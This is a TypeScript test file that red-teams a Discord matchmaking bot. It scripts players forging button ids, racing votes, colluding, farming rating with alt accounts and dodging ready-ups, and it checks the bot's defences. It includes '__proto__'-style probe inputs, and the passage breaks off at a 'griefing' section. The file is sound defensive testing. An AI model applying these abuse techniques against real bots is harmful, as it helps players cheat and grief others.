/**
 * Red team: ordinary players (alone, with colluding friends, with alt accounts) trying to break the queues and the
 * match flow. None of them is an administrator.
 *
 * Each test is one attack, named for what the attacker does and how the bot is expected to defend. A plain `it`
 * pins a defence that holds. An `it.failing` is an attack that currently SUCCEEDS: the test states the desired
 * defence, and the comment above it describes the exploit.
 *
 * A real client can replay any button customId on any message it can see, so `forge` sends raw button interactions:
 * ids of other matches, of finished matches, and of buttons that are not shown at the moment. (The full match id is
 * only visible to the players of a match - the channel name and the results channel show its first 8 characters -
 * so the forged ids of foreign matches below assume a leak, e.g. a player of that match sharing it.)
 */
import { EmulatedMessage, EmulatedTextChannel, InteractionResult, ScriptedPlayer, World } from '../emulator';
import {
  CANCEL_COOLDOWN_MS,
  CLOSE_DELAY_MS,
  MESSAGE_UPDATE_MS,
  MINUTE_MS,
  READY_MISS_BAN_MS,
  READY_TIMEOUT_MS,
  RunningMatch,
  VOTE_TIMEOUT_MS,
  cancelCooldownRefusal,
  fields,
  findMatch,
  isBlocked,
  joinQueue,
  letReadyUpTimeOut,
  matchOf,
  penaltyOf,
  readyMissRefusal,
  readyUp,
  staleClick,
  startMatch,
  vote,
  IDLE_CHANNELS,
} from './helpers';

const FOUR = ['alice', 'bob', 'carol', 'dave'];

let world: World;
let duel: EmulatedTextChannel; // the 1v1 queue
let queue: EmulatedTextChannel; // the 2v2 queue

/** The queue message: a message every member of the guild can see, used as the carrier of forged button ids. */
function publicMessage(): EmulatedMessage {
  return queue.history[0];
}

/** A crafted button interaction: `customId` does not have to be a button of the message (or of any message). */
function forge(player: ScriptedPlayer, customId: string, on: EmulatedMessage = publicMessage()) {
  return staleClick(world, player, on, customId);
}

/** What the queue message shows once pending updates are through. */
async function fillState(channel: EmulatedTextChannel = queue): Promise<string> {
  await world.advance(MESSAGE_UPDATE_MS);
  return fields(channel.history[0])['Players in Queue'];
}

/** A majority of the match votes for the given team ("Red" or "Blue"). */
async function decide(match: RunningMatch, winner: 'Red' | 'Blue'): Promise<void> {
  const needed = Math.floor(match.players.length / 2) + 1;
  await vote(match, match.players.slice(0, needed), `${winner} Wins`);
  await world.advance(MESSAGE_UPDATE_MS);
}

/** After this long every ban for a missed ready-up is over. */
const LONGEST_BAN_MS = Math.max(...READY_MISS_BAN_MS);

async function passCloseDelay(): Promise<void> {
  await world.advance(CLOSE_DELAY_MS + MESSAGE_UPDATE_MS);
}

/** Nothing the bot treats as an error was logged, and no interaction handler threw. */
function expectNoErrors(...replies: InteractionResult[]): void {
  for (const reply of replies) expect(reply.errors).toEqual([]);
  expect(world.logs.error).toEqual([]);
}

beforeEach(async () => {
  world = await World.start();
  duel = world.channel('duel-1v1');
  queue = world.channel('duel-2v2');
});

afterEach(() => world.dispose());

describe('forged and stale button ids', () => {
  it('a player who is not in the match cannot vote in it via a forged button id', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [eve, mallory, trent] = world.players('eve', 'mallory', 'trent');

    const replies = [];
    for (const outsider of [eve, mallory, trent]) replies.push(await forge(outsider, `vote_team1_${match.id}`));

    expect(replies.map((reply) => reply.content)).toEqual(Array(3).fill('You are not in this match!'));
    expect(replies.every((reply) => reply.ephemeral)).toBe(true);
    expect(match.doc()).toMatchObject({ state: 'in_progress', votes: { team1: [], team2: [], cancel: [] } });
    expect(world.results()).toEqual([]);
  });

  it('a player who is not in the match cannot ready up for it or cancel it via forged button ids', async () => {
    const match = await findMatch(world, 'duel-2v2', FOUR);
    const eve = world.player('eve');

    const ready = await forge(eve, `ready_${match.id}`);
    await readyUp(world, match);
    const cancels = [];
    for (const outsider of world.players('eve', 'mallory', 'trent')) {
      cancels.push(await forge(outsider, `vote_cancel_${match.id}`));
    }

    expect(ready.content).toBe('You are not in this match!');
    expect(cancels.map((reply) => reply.content)).toEqual(Array(3).fill('You are not in this match!'));
    expect(match.doc()).toMatchObject({ state: 'in_progress', votes: { cancel: [] } });
    expect(match.doc().readyPlayers).toHaveLength(4);
    expect(match.doc().readyPlayers).not.toContain(eve.id);
  });

  it('a player who was not in the match cannot get queued through its auto-join button id', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    const eve = world.player('eve');

    const reply = await forge(eve, `autojoin_queue_${match.id}`);
    await passCloseDelay();

    expect(reply.content).toBe('You were not in this match!');
    expect(world.playerDoc(eve)).toBeUndefined();
    expect(await fillState()).toBe('0/4');
  });

  it('an outsider who refreshes a foreign match via a forged id learns nothing about it', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);

    const reply = await forge(world.player('eve'), `refresh_match_${match.id}`);

    expect(reply.ephemeral).toBe(true);
    expect(reply.text).toBe('🔄 Refreshed!');
    expect(reply.message?.embeds ?? []).toEqual([]);
  });

  it('a player cannot skip the ready-up of the others by forging the vote buttons early', async () => {
    const match = await findMatch(world, 'duel-2v2', FOUR);
    const [a, b, c] = match.players;
    for (const player of [a, b, c]) await player.clickIn(match.channel, 'Ready Up!');

    const replies = [];
    for (const player of [a, b, c])
      replies.push(await forge(player, `vote_team1_${match.id}`, match.channel.history[0]));
    for (const player of [a, b, c]) replies.push(await forge(player, `vote_cancel_${match.id}`));

    expect(new Set(replies.map((reply) => reply.content))).toEqual(
      new Set(['Voting is no longer available for this match!']),
    );
    expect(match.doc()).toMatchObject({ state: 'ready_up', votes: { team1: [], team2: [], cancel: [] } });
    expect(world.results()).toEqual([]);
  });

  it('a player cannot register for auto-join while the match is still running', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [cheat] = match.players;

    const reply = await forge(cheat, `autojoin_queue_${match.id}`);
    await decide(match, 'Red');
    await passCloseDelay();

    expect(reply.content).toBe('Auto-join is only available once the match has ended.');
    expect(world.playerDoc(cheat)?.currentQueues).toEqual([]);
  });

  it('a late forged ready click does not send a started match back to the ready phase', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await vote(match, match.players.slice(0, 2), 'Red Wins');

    const reply = await forge(match.players[0], `ready_${match.id}`);

    expect(reply.content).toBe('Ready-up is no longer available for this match!');
    expect(match.doc().state).toBe('in_progress');
    expect(match.doc().votes.team1).toHaveLength(2);
  });

  it('replaying the vote buttons of a closed match records nothing and answers nobody', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();
    const ratingsBefore = JSON.stringify(world.ratings());

    const replies = [];
    for (const player of match.players) {
      replies.push(await forge(player, `vote_team2_${match.id}`));
      replies.push(await forge(player, `vote_cancel_${match.id}`));
      replies.push(await forge(player, `ready_${match.id}`));
      replies.push(await forge(player, `autojoin_queue_${match.id}`));
    }

    expect(replies.some((reply) => reply.acknowledged)).toBe(false);
    expect(world.results()).toHaveLength(1);
    expect(world.results()[0].winningTeam).toBe(1);
    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'completed', winningTeam: 1 });
    expect(JSON.stringify(world.ratings())).toBe(ratingsBefore);
    for (const player of match.players) expect(world.playerDoc(player)?.currentQueues).toEqual([]);
    expectNoErrors(...replies);
  });

  it('the winning votes of an earlier match cannot be replayed to decide the next one', async () => {
    const first = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    await decide(first, 'Red');
    await passCloseDelay();
    const second = await startMatch(world, 'duel-1v1', ['alice', 'bob']);

    for (const player of second.players) await forge(player, `vote_team1_${first.id}`, second.channel.history[0]);

    expect(second.doc()).toMatchObject({ state: 'in_progress', votes: { team1: [], team2: [] } });
    expect(world.results()).toHaveLength(1);
  });

  it('a player of one running match cannot vote in another running match', async () => {
    const mine = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    const theirs = await startMatch(world, 'duel-1v1', ['carol', 'dave']);

    const replies = [];
    for (const player of mine.players) {
      replies.push(await forge(player, `vote_team1_${theirs.id}`, mine.channel.history[0]));
    }

    expect(replies.map((reply) => reply.content)).toEqual(Array(2).fill('You are not in this match!'));
    expect(theirs.doc().votes).toMatchObject({ team1: [], team2: [], cancel: [] });
    expect(mine.doc().votes).toMatchObject({ team1: [], team2: [], cancel: [] });
  });

  it('malformed and unknown button ids are ignored without an answer and without an error', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [player] = match.players;
    const ids = [
      `vote_team3_${match.id}`,
      `vote_team1_${match.id}_`,
      `vote_team1_${match.id.slice(0, 8)}`,
      `VOTE_TEAM1_${match.id}`,
      `vote_team1_${match.id.toUpperCase()}`,
      'vote_team1_',
      `force_result_${match.id}`,
      `force_cancel_${match.id}`,
      `close_${match.id}`,
      'join_queue_',
      'join_queue_duel_9v9',
      'join_queue_duel_2v2 ',
      'join_queue_*',
      'show_rank_',
      'show_rank_constructor',
      '__proto__',
      'x'.repeat(100),
      '',
    ];

    const replies = [];
    for (const id of ids) replies.push(await forge(player, id, match.channel.history[0]));

    expect(replies.map((reply) => reply.acknowledged)).toEqual(ids.map(() => false));
    expect(match.doc()).toMatchObject({ state: 'in_progress', votes: { team1: [], team2: [], cancel: [] } });
    expect(world.playerDoc(player)?.currentQueues).toEqual([]);
    expectNoErrors(...replies);
  });

  it('the hidden "refresh queue" button id only refreshes: it changes nothing', async () => {
    const alice = world.player('alice');
    await alice.clickIn(queue, 'Join Queue');

    const replies = [];
    for (let i = 0; i < 10; i++) replies.push(await forge(world.player('eve'), 'refresh_queue_duel_2v2'));

    expect(new Set(replies.map((reply) => reply.content))).toEqual(new Set(['🔄 Refreshed!']));
    expect(await fillState()).toBe('1/4');
    expect(world.playerDoc(world.player('eve'))).toBeUndefined();
    expect(queue.history).toHaveLength(1);
    expectNoErrors(...replies);
  });

  it('the buttons of a sleeping queue do nothing, neither the disabled ones nor the replayed real ids', async () => {
    const alice = world.player('alice');
    await world.shutdownBot();

    const disabled = await alice.tryClickIn(queue, 'Join Queue', { force: true });
    const replayed = await forge(alice, 'join_queue_duel_2v2');

    expect([disabled.delivered, replayed.delivered]).toEqual([false, false]);
    expect(world.playerDoc(alice)).toBeUndefined();
  });

  it('the match buttons of a match that a crash killed are dead after the restart', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await vote(match, match.players.slice(0, 2), 'Red Wins');
    await world.restartBot({ kill: true });

    const replies = [];
    for (const player of match.players) replies.push(await forge(player, `vote_team1_${match.id}`));
    await passCloseDelay();

    expect(replies.some((reply) => reply.acknowledged)).toBe(false);
    expect(world.results()).toEqual([]);
    expect(match.doc()).toMatchObject({ state: 'cancelled', outcome: 'cancelled' });
    expect(world.ratings()).toEqual([]);
  });
});

describe('rating manipulation', () => {
  it('one team cannot win a 2v2 by voting for itself: two of four decide nothing', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);

    for (let round = 0; round < 3; round++) await vote(match, match.red, 'Red Wins');
    await world.advance(MESSAGE_UPDATE_MS);

    expect(match.doc()).toMatchObject({ state: 'in_progress', outcome: null });
    expect(match.doc().votes.team1).toEqual(match.red.map((player) => player.id));
    expect(world.results()).toEqual([]);
  });

  it('a player cannot win a 1v1 without the vote of the opponent', async () => {
    const match = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    const [cheat] = match.red;

    for (const button of ['Red Wins', 'Blue Wins', 'Red Wins', 'Red Wins']) await cheat.clickIn(match.channel, button);

    expect(match.doc()).toMatchObject({ state: 'in_progress', votes: { team1: [cheat.id], team2: [], cancel: [] } });
    expect(world.results()).toEqual([]);
  });

  it('a vote counts once however often and however fast the button is clicked', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [a, b] = match.red;

    const replies = await Promise.all(
      [a, b, a, b, a, b, a, b, a, b].map((player) => player.clickIn(match.channel, 'Red Wins')),
    );
    await world.advance(MESSAGE_UPDATE_MS);

    expect(match.doc().votes.team1.sort()).toEqual([a.id, b.id].sort());
    expect(match.doc().state).toBe('in_progress');
    expect(world.results()).toEqual([]);
    expectNoErrors(...replies);
  });

  it('a player cannot hold two votes at once by voting for two choices at the same time', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [cheat] = match.players;

    await Promise.all([
      cheat.clickIn(match.channel, 'Red Wins'),
      cheat.clickIn(match.channel, 'Blue Wins'),
      cheat.clickIn(match.channel, 'Cancel Match'),
    ]);

    const { team1, team2, cancel } = match.doc().votes;
    expect([...team1, ...team2, ...cancel]).toEqual([cheat.id]);
  });

  it('a result cannot be flipped or cancelled during the close delay', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');

    const replies = [];
    for (const player of match.players) replies.push(await forge(player, `vote_team2_${match.id}`));
    for (const player of match.players) replies.push(await forge(player, `vote_cancel_${match.id}`));
    await passCloseDelay();

    expect(new Set(replies.map((reply) => reply.content))).toEqual(
      new Set(['Voting is no longer available for this match!']),
    );
    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'completed', winningTeam: 1 });
    expect(world.results()).toHaveLength(1);
    expect(world.results()[0].winningTeam).toBe(1);
    expect(world.ratings()).toHaveLength(4);
  });

  it('a cancelled match cannot be given a result during the close delay', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await vote(match, match.players.slice(0, 3), 'Cancel Match');
    await world.advance(MESSAGE_UPDATE_MS);

    for (const player of match.players) await forge(player, `vote_team1_${match.id}`);
    await passCloseDelay();

    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled', winningTeam: null });
    expect(world.results()).toEqual([]);
    expect(world.ratings()).toEqual([]);
  });

  it('a match that timed out in the ready phase cannot be given a result by forged votes', async () => {
    const match = await findMatch(world, 'duel-1v1', ['alice', 'bob']);
    await world.advance(READY_TIMEOUT_MS);

    for (const player of match.players) await forge(player, `ready_${match.id}`);
    for (const player of match.players) await forge(player, `vote_team1_${match.id}`);
    await passCloseDelay();

    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled' });
    expect(world.results()).toEqual([]);
  });

  it('opposing deciding votes that arrive together produce exactly one, consistent outcome', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [r1, r2] = match.red;
    const [b1, b2] = match.blue;
    await vote(match, [r1, r2], 'Red Wins');
    await vote(match, [b1], 'Blue Wins');

    // b2 could decide for Red; at the same moment Red's own players try to flip or cancel.
    await Promise.all([
      b2.clickIn(match.channel, 'Red Wins'),
      r1.clickIn(match.channel, 'Cancel Match'),
      r2.clickIn(match.channel, 'Blue Wins'),
      b1.clickIn(match.channel, 'Cancel Match'),
    ]);
    await passCloseDelay();

    const doc = match.doc();
    expect(doc.state).toBe('closed');
    expect(world.results()).toHaveLength(doc.outcome === 'completed' ? 1 : 0);
    expect(world.ratings()).toHaveLength(doc.outcome === 'completed' ? 4 : 0);
    if (doc.outcome === 'completed') expect(world.results()[0].winningTeam).toBe(doc.winningTeam);
    expect(world.channel('duel-results').history).toHaveLength(doc.outcome === 'completed' ? 1 : 0);
    expectNoErrors();
  });

  it('a result voted just before the vote timeout stands; votes after the timeout count for nothing', async () => {
    const decided = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    const expired = await startMatch(world, 'duel-1v1', ['carol', 'dave']);

    // Both matches started within the last two seconds.
    await world.advance(VOTE_TIMEOUT_MS - 5000);
    await vote(decided, decided.players, 'Blue Wins');
    await world.advance(5000);
    const late = [];
    for (const player of expired.players) late.push(await forge(player, `vote_team1_${expired.id}`));
    await passCloseDelay();

    expect(late.map((reply) => reply.content)).toEqual(Array(2).fill('Voting is no longer available for this match!'));
    expect(decided.doc()).toMatchObject({ state: 'closed', outcome: 'completed', winningTeam: 2 });
    expect(expired.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled' });
    expect(world.results().map((result) => result.matchId)).toEqual([decided.id]);
  });

  it('the deciding vote counts once even when the database is slow and everyone keeps clicking', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await vote(match, match.players.slice(0, 2), 'Red Wins');
    const gate = world.db.pause('MatchResult.save');

    const deciding = match.players[2].tryClickIn(match.channel, 'Red Wins');
    await gate.reached;
    const impatient = Promise.all(match.players.map((player) => forge(player, `vote_team1_${match.id}`)));
    await world.advance(1000);
    gate.release();
    await deciding;
    await impatient;
    await passCloseDelay();

    expect(world.results()).toHaveLength(1);
    expect(world.ratings()).toHaveLength(4);
    expect(world.channel('duel-results').history).toHaveLength(1);
  });

  it('a result that was decided before a crash is not counted twice after the restart', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    const before = world.ratings().map((row) => [row.player, row.ordinalAfter]);

    await world.restartBot({ kill: true });
    await world.restartBot({ kill: true });
    for (const player of match.players) await forge(player, `vote_team1_${match.id}`);

    expect(world.results()).toHaveLength(1);
    expect(world.ratings()).toHaveLength(4);
    expect(world.ratings().map((row) => [row.player, row.ordinalAfter])).toEqual(before);
  });
});

describe('inherent to player-reported results (documented, not defended)', () => {
  it('three colluding accounts in a 2v2 out-vote the fourth player, whatever happened in the game', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const victim = match.red[0];
    const colluders = match.players.filter((player) => player !== victim);

    await vote(match, colluders, 'Blue Wins');
    await passCloseDelay();

    expect(world.results()[0]).toMatchObject({ winningTeam: 2, resultSource: 'votes' });
    expect(world.ratings({ player: victim.id })[0].ordinalDiff).toBeLessThan(0);
  });

  it('the loser of a 1v1 avoids the rating loss by never voting: the match is cancelled after two hours', async () => {
    const match = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    const [winner, loser] = match.players;
    await winner.clickIn(match.channel, match.red.includes(winner) ? 'Red Wins' : 'Blue Wins');

    // The winner is locked in the match for the whole time.
    await world.advance(VOTE_TIMEOUT_MS - 1000);
    expect((await winner.clickIn(queue, 'Join Queue')).content).toBe('You are already in a match!');
    await world.advance(1000 + CLOSE_DELAY_MS);

    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled' });
    expect(world.results()).toEqual([]);
    expect(world.ratings()).toEqual([]);
    expect(world.playerDoc(loser)?.currentMatch).toBeNull();
  });

  it('two alt accounts that trade wins in the 1v1 queue both climb the leaderboard', async () => {
    for (let game = 0; game < 6; game++) {
      const match = await startMatch(world, 'duel-1v1', ['alt-one', 'alt-two']);
      const winner = world.player(game % 2 === 0 ? 'alt-one' : 'alt-two');
      await vote(match, match.players, match.red.includes(winner) ? 'Red Wins' : 'Blue Wins');
      await passCloseDelay();
    }

    const latest = (name: string) => world.ratings({ player: world.player(name).id }).at(-1)!;
    expect(world.results()).toHaveLength(6);
    // Nobody ever beat anyone else, yet both displayed ratings are above where a new player starts.
    expect(latest('alt-one').ordinalAfter).toBeGreaterThan(0);
    expect(latest('alt-two').ordinalAfter).toBeGreaterThan(0);
  });
});

describe('dodging the ready-up', () => {
  let dodger: ScriptedPlayer;
  let victim: ScriptedPlayer;

  beforeEach(() => {
    [dodger, victim] = world.players('dodger', 'victim');
  });

  /** Dodger and victim are matched in the 1v1 queue; only the victim readies up. Returns when it timed out. */
  async function dodge(): Promise<{ match: RunningMatch; timedOutAt: number }> {
    const waiting = (player: ScriptedPlayer) => world.playerDoc(player)?.currentQueues.includes('duel_1v1');
    await joinQueue(
      duel,
      [victim, dodger].filter((player) => !waiting(player)),
    );
    const match = matchOf(world, dodger);
    const timedOutAt = await letReadyUpTimeOut(world, match, [victim]);
    return { match, timedOutAt };
  }

  it('a player who never readies up costs the others three minutes and is banned from the queues for it', async () => {
    const match = await findMatch(world, 'duel-2v2', FOUR);
    const slacker = match.players[0];
    const others = match.players.slice(1);

    const timedOutAt = await letReadyUpTimeOut(world, match, others);
    await passCloseDelay();

    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled' });
    expect(world.results()).toEqual([]);
    // The players who were ready are put back into the queue, where only the fourth player is missing again.
    for (const player of others) {
      expect(world.playerDoc(player)).toMatchObject({ currentQueues: ['duel_2v2'], currentMatch: null });
      expect(isBlocked(world, player)).toBe(false);
    }
    expect((await slacker.clickIn(queue, 'Join Queue')).content).toBe(readyMissRefusal(timedOutAt + MINUTE_MS));
    expect(await fillState()).toBe('3/4');
  });

  it('a banned player who hammers the join buttons is refused every time and the ban does not change', async () => {
    const { timedOutAt } = await dodge();
    await passCloseDelay();
    const before = penaltyOf(world, dodger);

    const replies = await Promise.all([
      ...Array.from({ length: 20 }, () => dodger.tryClickIn(duel, 'Join Queue')),
      ...Array.from({ length: 20 }, () => dodger.tryClickIn(queue, 'Join Queue')),
      ...Array.from({ length: 10 }, () => forge(dodger, 'join_queue_duel_1v1')),
    ]);

    expect(new Set(replies.map((reply) => reply.content))).toEqual(new Set([readyMissRefusal(timedOutAt + MINUTE_MS)]));
    expect(replies.every((reply) => reply.ephemeral)).toBe(true);
    expect(world.playerDoc(dodger)).toMatchObject({ currentQueues: [], currentMatch: null });
    expect(penaltyOf(world, dodger)).toEqual(before);
    // Only the victim, who was ready and is put back automatically, waits in the 1v1 queue.
    expect(await fillState(duel)).toBe('1/2');
    expect(await fillState(queue)).toBe('0/4');
    expectNoErrors(...replies);
  });

  // Auto-join used to put the dodger straight back into the queue (and into the next match with the same victim).
  it('a player who let the ready-up time out cannot get back in through the auto-join of that match', async () => {
    const { match } = await dodge();
    await world.advance(MESSAGE_UPDATE_MS);
    const registered = await dodger.clickIn(match.channel, 'Auto-join');
    await victim.clickIn(match.channel, 'Auto-join');
    // Toggling it off and on again, or forging the id, changes nothing either.
    await forge(dodger, `autojoin_queue_${match.id}`, match.channel.history[0]);
    await forge(dodger, `autojoin_queue_${match.id}`, match.channel.history[0]);
    await passCloseDelay();

    expect(registered.content).toContain('Added to auto-join list');
    expect(world.matches()).toHaveLength(1);
    expect(world.playerDoc(dodger)).toMatchObject({ currentQueues: [], currentMatch: null });
    // The victim, who was ready, is back in the queue and waits for somebody else.
    expect(world.playerDoc(victim)).toMatchObject({ currentQueues: ['duel_1v1'], currentMatch: null });
    expect(await fillState(duel)).toBe('1/2');
    expect(dodger.dms().at(-1)?.content).toContain('You were not put back into the **Duel 1v1** queue automatically.');
    expectNoErrors();
  });

  it('the ban cannot be shaken off by leaving and rejoining, or by trying the other queue', async () => {
    // The dodger waited in both queues when the match was found.
    await dodger.clickIn(queue, 'Join Queue');
    const { timedOutAt } = await dodge();
    await passCloseDelay();
    const refusal = readyMissRefusal(timedOutAt + MINUTE_MS);

    const replies = [];
    for (const channel of [duel, queue]) {
      replies.push(await dodger.clickIn(channel, 'Leave Queue'));
      replies.push(await dodger.clickIn(channel, 'Join Queue'));
    }

    expect(replies.map((reply) => reply.content)).toEqual([
      'You are not in this queue!',
      refusal,
      'You are not in this queue!',
      refusal,
    ]);
    expect(world.playerDoc(dodger)?.currentQueues).toEqual([]);
    expect(await fillState(queue)).toBe('0/4');
  });

  it.each([
    ['a graceful restart', false],
    ['a crash', true],
  ])('the ban is still there after %s of the bot', async (_name, kill) => {
    await dodge();
    await passCloseDelay();
    await world.advance(MINUTE_MS);
    const { timedOutAt } = await dodge();
    await passCloseDelay();
    const until = timedOutAt + 5 * MINUTE_MS;

    await world.restartBot({ kill });
    await world.restartBot({ kill });
    await world.advance(MESSAGE_UPDATE_MS);

    expect((await dodger.clickIn(duel, 'Join Queue')).content).toBe(readyMissRefusal(until));
    expect((await dodger.clickIn(queue, 'Join Queue')).content).toBe(readyMissRefusal(until));
    expect(penaltyOf(world, dodger)).toMatchObject({ misses: 2, blockedUntil: until });
    expect(world.playerDoc(dodger)?.currentQueues).toEqual([]);
  });

  // The crash kills the match before its ready timeout: nobody "missed" anything, so nobody is banned - but the
  // dodger gains nothing either, the match is gone for both.
  it('a crash in the middle of the ready-up is not counted as a miss for anybody', async () => {
    await joinQueue(duel, [dodger, victim]);
    await victim.clickIn(matchOf(world, dodger).channel, 'Ready Up!');

    await world.restartBot({ kill: true });

    expect(isBlocked(world, dodger)).toBe(false);
    expect(isBlocked(world, victim)).toBe(false);
    expect(penaltyOf(world, dodger).misses).toBe(0);
  });

  it('an account that always dodges to grief one victim is locked out longer each time; the victim never is', async () => {
    const started = Date.now();
    const bans: number[] = [];
    for (let round = 0; round < 5; round++) {
      const { timedOutAt } = await dodge();
      await passCloseDelay();

      // The victim is back in the queue at once, the griefer is not.
      expect(penaltyOf(world, victim)).toEqual({ misses: 0, blockedUntil: null, reason: null, lastMissAt: null });
      expect(world.playerDoc(victim)).toMatchObject({ currentQueues: ['duel_1v1'], currentMatch: null });
      const until = penaltyOf(world, dodger).blockedUntil!;
      bans.push((until - timedOutAt) / MINUTE_MS);
      expect((await dodger.clickIn(duel, 'Join Queue')).content).toBe(readyMissRefusal(until));
      await world.advance(until - Date.now());
    }

    expect(bans).toEqual([1, 5, 30, 60, 60]);
    // Five ruined matches took the griefer more than two and a half hours instead of a quarter of an hour.
    expect(Date.now() - started).toBeGreaterThan(156 * MINUTE_MS);
    expect(world.matches({ outcome: 'cancelled' })).toHaveLength(5);
    expectNoErrors();
  });

  it('two accounts taking turns to dodge the same victim are each banned for their own misses', async () => {
    const accomplice = world.player('accomplice');
    const misses: Record<string, number> = {};

    for (const griefer of [dodger, accomplice, dodger, accomplice]) {
      if (isBlocked(world, griefer)) await world.advance(penaltyOf(world, griefer).blockedUntil! - Date.now());
      await joinQueue(duel, [victim, griefer]);
      await letReadyUpTimeOut(world, matchOf(world, victim), [victim]);
      await passCloseDelay();
      misses[griefer.name] = penaltyOf(world, griefer).misses;
    }

    expect(misses).toEqual({ dodger: 2, accomplice: 2 });
    expect(penaltyOf(world, victim)).toEqual({ misses: 0, blockedUntil: null, reason: null, lastMissAt: null });
  });

  it('a player who readies up one millisecond before the timeout is not penalised: the match starts', async () => {
    await joinQueue(duel, [dodger, victim]);
    const match = matchOf(world, dodger);
    await victim.clickIn(match.channel, 'Ready Up!');
    await world.advance(READY_TIMEOUT_MS - 1);

    const reply = await dodger.clickIn(match.channel, 'Ready Up!');
    await world.advance(READY_TIMEOUT_MS);

    expect(reply.content).toBe('You are ready!');
    expect(match.doc().state).toBe('in_progress');
    expect(isBlocked(world, dodger)).toBe(false);
    expect(penaltyOf(world, dodger).misses).toBe(0);
  });

  // The click is on its way when the timer fires. Whichever wins, the outcome is consistent: either the match
  // started and nobody is penalised, or it timed out and exactly the player who was not ready in time is.
  it.each([
    ['in flight when the timeout fires', 0],
    ['slowed down by Discord across the timeout', 1],
  ])('a ready click %s gives a started match without penalty or a timeout with one', async (_name, variant) => {
    await joinQueue(duel, [dodger, victim]);
    const match = matchOf(world, dodger);
    await victim.clickIn(match.channel, 'Ready Up!');
    await world.advance(READY_TIMEOUT_MS - 1);

    const gate = variant === 1 ? world.discord.pause('interaction.deferReply') : null;
    const click = dodger.tryClickIn(match.channel, 'Ready Up!');
    if (gate) await gate.reached;
    await world.advance(1);
    gate?.release();
    const reply = await click;
    await passCloseDelay();

    const started = match.doc().outcome !== 'cancelled';
    if (started) {
      expect(reply.content).toBe('You are ready!');
      expect(match.doc().state).toBe('in_progress');
      expect(isBlocked(world, dodger)).toBe(false);
    } else {
      expect(reply.content).toBe('Ready-up is no longer available for this match!');
      expect(match.doc().readyPlayers).toEqual([victim.id]);
      expect(penaltyOf(world, dodger)).toMatchObject({ misses: 1, reason: 'ready_miss' });
    }
    expect(penaltyOf(world, victim)).toEqual({ misses: 0, blockedUntil: null, reason: null, lastMissAt: null });
    expectNoErrors(reply);
  });
});

describe('the cooldown after a cancelled match', () => {
  let match: RunningMatch;
  let until: number;

  beforeEach(async () => {
    match = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    await vote(match, match.players, 'Cancel Match');
    until = Date.now() + CANCEL_COOLDOWN_MS;
    await world.advance(MESSAGE_UPDATE_MS);
  });

  it('cannot be skipped by hammering the join buttons of every queue', async () => {
    await passCloseDelay();
    const [alice] = match.players;

    const replies = await Promise.all([
      ...Array.from({ length: 15 }, () => alice.tryClickIn(duel, 'Join Queue')),
      ...Array.from({ length: 15 }, () => alice.tryClickIn(queue, 'Join Queue')),
      ...Array.from({ length: 5 }, () => forge(alice, 'join_queue_duel_2v2')),
    ]);

    expect(new Set(replies.map((reply) => reply.content))).toEqual(new Set([cancelCooldownRefusal(until)]));
    expect(world.playerDoc(alice)?.currentQueues).toEqual([]);
    expect(penaltyOf(world, alice).blockedUntil).toBe(until);
    expectNoErrors(...replies);
  });

  it('cannot be skipped through the auto-join of the cancelled match, however often it is toggled', async () => {
    for (const player of match.players) {
      await player.clickIn(match.channel, 'Auto-join');
      await forge(player, `autojoin_queue_${match.id}`, match.channel.history[0]);
      await forge(player, `autojoin_queue_${match.id}`, match.channel.history[0]);
    }
    await passCloseDelay();

    expect(world.matches()).toHaveLength(1);
    for (const player of match.players) {
      expect(world.playerDoc(player)).toMatchObject({ currentQueues: [], currentMatch: null });
    }
    expect(await fillState(duel)).toBe('0/2');
  });

  it.each([
    ['a graceful restart', false],
    ['a crash', true],
  ])('is still running after %s of the bot', async (_name, kill) => {
    await world.restartBot({ kill });
    await world.advance(MESSAGE_UPDATE_MS);

    for (const player of match.players) {
      expect((await player.clickIn(duel, 'Join Queue')).content).toBe(cancelCooldownRefusal(until));
    }
    await world.advance(until - Date.now());
    expect((await match.players[0].clickIn(duel, 'Join Queue')).content).toBe('You joined the Duel 1v1 queue!');
  });

  it('does not make a later missed ready-up cheaper, nor the other way round', async () => {
    const [alice, bob] = match.players;
    await world.advance(until - Date.now());
    await joinQueue(duel, [alice, bob]);
    const timedOutAt = await letReadyUpTimeOut(world, matchOf(world, alice), [bob]);
    await passCloseDelay();

    expect(penaltyOf(world, alice)).toEqual({
      misses: 1,
      blockedUntil: timedOutAt + MINUTE_MS,
      reason: 'ready_miss',
      lastMissAt: timedOutAt,
    });
    // bob was ready: the cooldown he had is long over, and he has no miss.
    expect(isBlocked(world, bob)).toBe(false);
    expect(penaltyOf(world, bob).misses).toBe(0);
  });
});

describe('griefing', () => {
